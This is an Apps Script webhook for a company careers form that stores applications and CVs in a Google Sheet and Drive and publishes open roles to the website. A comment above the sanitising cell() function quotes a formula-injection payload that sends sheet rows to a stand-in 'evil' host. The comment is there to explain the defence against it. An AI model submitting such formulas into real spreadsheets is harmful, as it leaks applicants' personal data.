/**
 * arcvel careers form → Google Sheet webhook.
 *
 * This is separate from the contact-form webhook (google-sheet-webhook.gs) so
 * job applications live in their own spreadsheet, never in the leads sheet.
 *
 * Setup:
 *  1. Create a NEW Google Sheet named e.g. "arcvel Careers" (in the Google
 *     account for business@arcvel.tech). Do not reuse the leads sheet.
 *  2. Extensions → Apps Script. Delete the sample code, paste ALL of this file.
 *  3. In Apps Script Project Settings → Script Properties, add CAREERS_SHEET_WEBHOOK_TOKEN
 *     with a generated secret. Set the same value in .env.local and the Worker.
 *  4. Deploy → New deployment → type "Web app".
 *     (Updating an existing deployment? Deploy → Manage deployments → edit →
 *      Version: "New version". Saving the code alone does NOT change the live URL's code.)
 *       - Execute as: Me
 *       - Who has access: Anyone
 *     Click Deploy, authorize when prompted (Sheets, Drive, and sending email),
 *     and copy the Web app URL.
 *  5. Put that URL in .env.local as CAREERS_SHEET_WEBHOOK_URL, then restart
 *     `next dev`. In production, set CAREERS_SHEET_WEBHOOK_URL (and the token)
 *     as secrets on the Cloudflare Worker.
 *
 * Each application is appended as one row to an "Applications" tab (created on
 * first run, with a header row). The CV is saved to the Drive folder CV_FOLDER
 * (created on first use, private to this account) and linked from the row.
 * No email is sent by default: CV attachments filled the inbox, and the sheet
 * is the record. Set NOTIFY_TO to get an alert email again (with the CV
 * attached; Gmail quota: ~100 emails/day).
 *
 * Open roles (what the careers pages show)
 * ----------------------------------------
 * The site's open roles come from the "Roles" tab of this spreadsheet. The site
 * reads them at build time (GET <web app URL>?action=roles), so a change goes
 * live only after the site is rebuilt — that's what the Publish button does.
 *
 *  1. Reload the spreadsheet: an "arcvel" menu appears.
 *  2. The Roles tab (empty, with headers) is created automatically the first
 *     time the site reads it, or run arcvel → Set up Roles tab to create it now.
 *  3. Create a Cloudflare deploy hook: Workers & Pages → arcvel → Settings →
 *     Builds → Deploy Hooks → branch "main" → Create, and copy the URL.
 *     Here: Project Settings (gear) → Script Properties → Add property
 *     DEPLOY_HOOK_URL = that URL. Keep it private: anyone with it can trigger
 *     a deploy.
 *  4. Edit roles in the tab, then arcvel → Publish careers to website. The site
 *     rebuilds and the change is live in a few minutes.
 *
 * Roles tab columns: Status (Open / Closed), Slug (the page URL, e.g.
 * senior-software-engineer — leave empty to derive it from the role), Role,
 * Team, Type, Location, Experience, Posted (YYYY-MM-DD), Summary, and four list
 * columns — Stack, Responsibilities, Requirements, Nice to have — with one item
 * per line (Cmd+Enter / Ctrl+Enter starts a new line inside a cell).
 */

var NOTIFY_TO = '' // where application alerts are emailed (empty = no email; the sheet is the record)
var CV_FOLDER = 'arcvel Applications — CVs' // Drive folder that stores uploaded CVs
var CV_MAX_BYTES = 5 * 1024 * 1024 // Match lib/careers-config.ts.
var WEBHOOK_MAX_BYTES = 8 * 1024 * 1024 // Includes base64 overhead and application fields.

var HEADERS = ['Timestamp', 'Role', 'Name', 'Email', 'Phone', 'Location', 'Experience', 'Notice period', 'LinkedIn', 'Portfolio / GitHub', 'Heard via', 'CV', 'Why this role']

var FIELDS = [['Role', 'role'], ['Name', 'name'], ['Email', 'email'], ['Phone', 'phone'], ['Location', 'location'], ['Experience', 'experience'], ['Notice period', 'notice'], ['LinkedIn', 'linkedin'], ['Portfolio / GitHub', 'portfolio'], ['Heard via', 'referral']]

function doPost(e) {
  var secret = PropertiesService.getScriptProperties().getProperty('CAREERS_SHEET_WEBHOOK_TOKEN')
  if (!secret) return json({ ok: false, error: 'unauthorized' })
  if (!e || !e.postData || e.postData.length > WEBHOOK_MAX_BYTES) {
    return json({ ok: false, error: 'invalid request' })
  }

  var data
  try {
    data = JSON.parse(e.postData.contents)
  } catch (err) {
    return json({ ok: false, error: 'invalid request' })
  }
  if (!data || data.token !== secret) return json({ ok: false, error: 'unauthorized' })

  if (!data.cv || typeof data.cv.data !== 'string' || !data.cv.data) {
    return json({ ok: false, error: 'CV is required' })
  }

  var lock = LockService.getScriptLock()
  try {
    lock.waitLock(30000)
    var cvBytes = Utilities.base64Decode(data.cv.data)
    if (!cvBytes.length || cvBytes.length > CV_MAX_BYTES) {
      return json({ ok: false, error: 'CV must be 5 MB or smaller' })
    }
    var cvBlob = Utilities.newBlob(cvBytes, data.cv.type, data.cv.name)
    var cvUrl = cvFolder().createFile(cvBlob).getUrl()
    if (!cvUrl) return json({ ok: false, error: 'could not save CV' })

    var ss = SpreadsheetApp.getActiveSpreadsheet()
    var sheet = ss.getSheetByName('Applications') || ss.insertSheet('Applications')
    // Header is (re)written whenever it's missing or out of date, so an existing
    // sheet from an older version of this script picks up new columns.
    if (sheet.getLastRow() === 0 || sheet.getRange(1, 1, 1, HEADERS.length).getValues()[0].join('|') !== HEADERS.join('|')) {
      sheet.getRange(1, 1, 1, HEADERS.length).setValues([HEADERS]).setFontWeight('bold')
      sheet.setFrozenRows(1)
    }
    sheet.appendRow([
      new Date(),
      cell(data.role),
      cell(data.name),
      cell(data.email),
      cell(data.phone),
      cell(data.location),
      cell(data.experience),
      cell(data.notice),
      cell(data.linkedin),
      cell(data.portfolio),
      cell(data.referral),
      cvUrl,
      cell(data.note),
    ])

    // The CV and row are saved. A failed alert email does not undo delivery.
    // With alerts off, `mailed` is left out so the site doesn't log a warning.
    if (!NOTIFY_TO) return json({ ok: true })
    var mailed = false
    try {
      mailed = sendAlert(data, cvBlob, cvUrl)
    } catch (err) {
      console.error('Alert email failed', err)
    }
    return json({ ok: true, mailed: mailed })
  } catch (err) {
    console.error('Sheet submission failed')
    return json({ ok: false, error: 'could not save submission' })
  } finally {
    if (lock.hasLock()) lock.releaseLock()
  }
}

function cvFolder() {
  var folders = DriveApp.getFoldersByName(CV_FOLDER)
  return folders.hasNext() ? folders.next() : DriveApp.createFolder(CV_FOLDER)
}

function sendAlert(data, cvBlob, cvUrl) {
  if (!NOTIFY_TO) return false
  var rows = FIELDS.map(function (f) {
    return '<tr><td style="padding:6px 16px 6px 0;color:#8d9aaa;font:14px/1.5 sans-serif;vertical-align:top">' + esc(f[0]) + '</td><td style="padding:6px 0;color:#0b0f14;font:14px/1.5 sans-serif">' + esc(data[f[1]] || '—') + '</td></tr>'
  }).join('')
  var cvLine = cvUrl ? '<p style="font:14px sans-serif"><a href="' + esc(cvUrl) + '">Open CV in Drive</a> (also attached)</p>' : ''
  var html = '<div style="max-width:560px"><h2 style="font:600 18px sans-serif;color:#0b0f14">New application — ' + esc(data.role || 'Unknown role') + '</h2><table style="border-collapse:collapse;margin:12px 0">' + rows + '</table>' + cvLine + '<p style="color:#8d9aaa;font:14px sans-serif;margin:16px 0 4px">Why this role</p><p style="color:#0b0f14;font:14px/1.7 sans-serif;white-space:pre-wrap">' + esc(data.note || '') + '</p></div>'
  var text = FIELDS.map(function (f) { return f[0] + ': ' + (data[f[1]] || '—') }).join('\n') + (cvUrl ? '\nCV: ' + cvUrl : '') + '\n\nWhy this role:\n' + (data.note || '')
  // The recipient is fixed; the applicant's address only goes in replyTo, so
  // the form can never be used to send mail to anyone else.
  var mail = {
    to: NOTIFY_TO,
    replyTo: data.email || undefined,
    name: 'arcvel Careers',
    subject: 'New application: ' + (data.role || 'Unknown role') + ' — ' + (data.name || 'Unknown'),
    htmlBody: html,
    body: text,
  }
  if (cvBlob) mail.attachments = [cvBlob]
  MailApp.sendEmail(mail)
  return true
}

// --- Open roles (read by the website at build time) ---------------------------

var ROLE_HEADERS = ['Status', 'Slug', 'Role', 'Team', 'Type', 'Location', 'Experience', 'Posted', 'Summary', 'Stack', 'Responsibilities', 'Requirements', 'Nice to have']


// GET ?action=roles → { ok: true, roles: [...] } with the Open roles, in sheet
// order. Roles are public page content, so this needs no token.
function doGet(e) {
  if (!e || !e.parameter || e.parameter.action !== 'roles') {
    return json({ ok: false, error: 'unknown action' })
  }
  try {
    var result = readRoles()
    return json({ ok: true, roles: result.roles, skipped: result.problems })
  } catch (err) {
    console.error('Sheet submission failed')
    return json({ ok: false, error: 'could not save submission' })
  }
}

// Reads the Roles tab. Rows that aren't Open are ignored; Open rows missing a
// required field are skipped and reported, so one bad row never breaks a build.
function readRoles() {
  var ss = SpreadsheetApp.getActiveSpreadsheet()
  // First read on a fresh sheet: create the tab with the starter roles, so the
  // site never needs someone to run the menu item before it can publish.
  var sheet = ss.getSheetByName('Roles') || createRolesTab(ss)
  var range = sheet.getDataRange()
  var values = range.getDisplayValues()
  var rawValues = range.getValues()
  var header = values.shift().map(function (h) { return String(h).trim().toLowerCase() })
  rawValues.shift()
  var col = function (name) { return header.indexOf(name.toLowerCase()) }
  var get = function (row, name) { var i = col(name); return i < 0 ? '' : String(row[i] || '').trim() }
  var list = function (row, name) { return get(row, name).split(/\r?\n/).map(function (s) { return s.replace(/^[-•*]\s*/, '').trim() }).filter(String) }

  var roles = []
  var problems = []
  var seen = {}
  values.forEach(function (row, i) {
    var status = get(row, 'Status').toLowerCase()
    if (!status || status === 'closed') return
    if (status !== 'open') {
      problems.push('Row ' + (i + 2) + ' (' + (get(row, 'Role') || 'untitled') + '): Status must be Open or Closed (got "' + get(row, 'Status') + '")')
      return
    }
    var role = {
      slug: slugify(get(row, 'Slug') || get(row, 'Role')),
      role: get(row, 'Role'),
      team: get(row, 'Team'),
      type: get(row, 'Type') || 'Full-time',
      location: get(row, 'Location') || 'Remote',
      experience: get(row, 'Experience'),
      posted: postedIso(get(row, 'Posted'), col('Posted') < 0 ? '' : rawValues[i][col('Posted')]),
      summary: get(row, 'Summary'),
      stack: list(row, 'Stack'),
      responsibilities: list(row, 'Responsibilities'),
      requirements: list(row, 'Requirements'),
      niceToHave: list(row, 'Nice to have'),
    }
    var missing = ['role', 'team', 'experience', 'summary'].filter(function (k) { return !role[k] })
    if (!role.responsibilities.length) missing.push('responsibilities')
    if (!role.requirements.length) missing.push('requirements')
    if (!role.posted) missing.push('posted (a date, ideally YYYY-MM-DD)')
    if (seen[role.slug]) missing.push('a unique slug')
    if (missing.length) {
      problems.push('Row ' + (i + 2) + ' (' + (role.role || 'untitled') + '): needs ' + missing.join(', '))
      return
    }
    seen[role.slug] = true
    roles.push(role)
  })
  return { roles: roles, problems: problems }
}

function postedIso(display, raw) {
  var s = String(display || '').trim()
  if (/^\d{4}-\d{2}-\d{2}$/.test(s)) return s
  if (Object.prototype.toString.call(raw) === '[object Date]' && !isNaN(raw.getTime())) {
    return Utilities.formatDate(raw, Session.getScriptTimeZone(), 'yyyy-MM-dd')
  }
  var t = Date.parse(s)
  if (!isNaN(t)) return Utilities.formatDate(new Date(t), Session.getScriptTimeZone(), 'yyyy-MM-dd')
  return ''
}

function slugify(s) {
  return String(s).toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-+|-+$/g, '')
}

// --- Spreadsheet menu -----------------------------------------------------------

function onOpen() {
  SpreadsheetApp.getUi()
    .createMenu('arcvel')
    .addItem('Publish careers to website', 'publishCareers')
    .addItem('Check roles', 'checkRoles')
    .addSeparator()
    .addItem('Set up Roles tab', 'setupRolesTab')
    .addToUi()
}

function setupRolesTab() {
  var ui = SpreadsheetApp.getUi()
  var ss = SpreadsheetApp.getActiveSpreadsheet()
  if (ss.getSheetByName('Roles')) {
    ui.alert('A "Roles" tab already exists. Rename or delete it first if you want to start over.')
    return
  }
  createRolesTab(ss)
  ui.alert('Roles tab created. Add a row per role, then use arcvel → Publish careers to website.')
}

// Builds an empty Roles tab (headers, formatting, Status dropdown). Used by the menu item and by
// readRoles() when the tab doesn't exist yet.
function createRolesTab(ss) {
  var sheet = ss.insertSheet('Roles', 0)
  sheet.getRange(1, 1, 1, ROLE_HEADERS.length).setValues([ROLE_HEADERS]).setFontWeight('bold')
  sheet.setFrozenRows(1)
  // Plain text (set before writing) keeps dates like 2026-10-07 from being
  // turned into Sheets dates and reformatted.
  sheet.getRange(2, 1, sheet.getMaxRows() - 1, ROLE_HEADERS.length).setNumberFormat('@').setWrap(true).setVerticalAlignment('top')
  sheet.getRange(2, 1, sheet.getMaxRows() - 1, 1).setDataValidation(
    SpreadsheetApp.newDataValidation().requireValueInList(['Open', 'Closed'], true).build()
  )
  sheet.setColumnWidths(1, 8, 130)
  sheet.setColumnWidths(9, 5, 320)
  SpreadsheetApp.flush()
  return sheet
}

function checkRoles() {
  var ui = SpreadsheetApp.getUi()
  var result = readRoles()
  var msg = result.roles.length + ' open role(s) will be shown:\n' + result.roles.map(function (r) { return '• ' + r.role + '  →  /careers/' + r.slug }).join('\n')
  if (result.problems.length) msg += '\n\nSkipped (fix these rows):\n' + result.problems.join('\n')
  ui.alert('Roles check', msg, ui.ButtonSet.OK)
}

function publishCareers() {
  var ui = SpreadsheetApp.getUi()
  var hook = PropertiesService.getScriptProperties().getProperty('DEPLOY_HOOK_URL')
  if (!hook) {
    ui.alert('Set DEPLOY_HOOK_URL first: Project Settings → Script Properties (see the notes at the top of the script).')
    return
  }
  var result = readRoles()
  var msg = 'Publish ' + result.roles.length + ' open role(s) to the website?\n\n' + result.roles.map(function (r) { return '• ' + r.role }).join('\n')
  if (result.problems.length) msg += '\n\nThese rows will be SKIPPED:\n' + result.problems.join('\n')
  if (ui.alert('Publish careers', msg, ui.ButtonSet.OK_CANCEL) !== ui.Button.OK) return

  var res = UrlFetchApp.fetch(hook, { method: 'post', muteHttpExceptions: true })
  if (res.getResponseCode() >= 300) {
    ui.alert('The website rebuild could not be started (HTTP ' + res.getResponseCode() + '). Check DEPLOY_HOOK_URL.\n\n' + res.getContentText().slice(0, 300))
    return
  }
  ui.alert('Publishing started. The careers pages update in a few minutes, once the site finishes rebuilding.')
}

// Sheets runs any value starting with = + - @ as a formula, so an applicant
// could submit e.g. =IMAGE("https://evil/?"&C:C) to leak other rows when the
// sheet is opened. A leading apostrophe forces it to be stored as plain text.
function cell(v) {
  var s = String(v || '')
  return /^[=+\-@\t\r]/.test(s) ? "'" + s : s
}

function esc(s) {
  return String(s).replace(/[&<>"']/g, function (c) {
    return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]
  })
}

function json(obj) {
  return ContentService.createTextOutput(JSON.stringify(obj)).setMimeType(ContentService.MimeType.JSON)
}
